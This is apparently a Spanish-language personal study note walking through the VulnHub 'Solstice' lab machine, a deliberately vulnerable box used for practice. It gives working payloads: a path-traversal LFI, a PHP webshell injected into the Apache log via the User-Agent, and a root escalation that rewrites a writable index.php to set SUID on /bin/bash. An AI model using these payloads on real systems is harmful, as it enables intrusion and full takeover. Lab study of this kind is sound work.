---
tipo: fuente
autor: "VulnHub"
url: "https://www.vulnhub.com/entry/solstice-1,499/"
formato: máquina
leido: 
aliases:
  - VulnHub Solstice
  - Solstice
tags:
  - dominio/web
  - plataforma/linux
---

# @vulnhub-solstice

## De qué va

Máquina **Solstice** de VulnHub (Linux, Fácil). Cadena **web → root**: un **LFI** se escala a RCE por **log poisoning**, y el root es un **servidor PHP interno corrido por root con el `index.php` escribible**.

## Cadena en una línea

Muchos puertos; en `:8593` `index.php?book=` es **LFI** → **log poisoning** de `access.log` (payload en User-Agent) → `www-data` → enum: SUID dir señuelo `/var/tmp/sv`, y `ps` muestra root corriendo `php -S 127.0.0.1:57 -t /var/tmp/sv` → el `index.php` de ese dir es `rwxrwxrwx` → escribo `system("chmod u+s /bin/bash")` → `curl localhost:57` → `bash -p` → `root`.

## Foothold — LFI → log poisoning

> **Técnica:** [[MOC - File inclusion]] · [[LFI a RCE - log poisoning]]
>
> 1. `:8593/index.php?book=../../../../etc/passwd` → **LFI**.
> 2. **Log poisoning:** `curl -A "<?php system(\$_GET['cmd']);?>" http://.../` envenena `access.log`; luego `?book=.../var/log/apache2/access.log&cmd=...` ejecuta.
> 3. **Confirma:** reverse shell `www-data`.

^foothold

## Root — servidor PHP interno escribible

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (procesos, puertos) · [[Servicio interno corrido por root - archivo escribible]] · [[pspy]]
>
> 1. `find / -perm -4000` → `/var/tmp/sv` (SUID en **dir**, es señuelo para guiar). `netstat -nat` + `ps -faux` → root corre `php -S 127.0.0.1:57 -t /var/tmp/sv`.
> 2. `/var/tmp/sv/index.php` es `rwxrwxrwx` → lo reescribo: `<?php system("chmod u+s /bin/bash"); ?>`.
> 3. `curl http://localhost:57/` (lo ejecuta root) → `bash -p`.
> 4. **Confirma:** shell root.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[LFI a RCE - log poisoning]] · [[Servicio interno corrido por root - archivo escribible]] (`probado:` → fecha real **solo si lo corrí**, `contexto: vulnhub-solstice`)
- [ ] Candidato a zettel: **servicio corrido por root cuyo archivo servido es escribible** — escribís código en el `index.php`/script que root ejecuta y lo disparás por el puerto interno. Enlace naranja arriba.
- [ ] Candidato a fila de matriz (`[[Enumeración de privesc Linux - matriz de referencia]]`): **enum de servicios internos** (`netstat`+`ps`) para hallar procesos de root en loopback.

## Notas

El foothold es **log poisoning** otra vez (cruza con [[@vulnhub-corrosion1]], [[@htb-trick]]). El root es instructivo: un **SUID en un directorio** (`/var/tmp/sv`) no sirve funcionalmente — es señuelo del autor para que mires ahí; lo real es que root sirve PHP desde ese dir y el `index.php` es escribible por todos. Patrón = "servicio privilegiado con payload mutable".
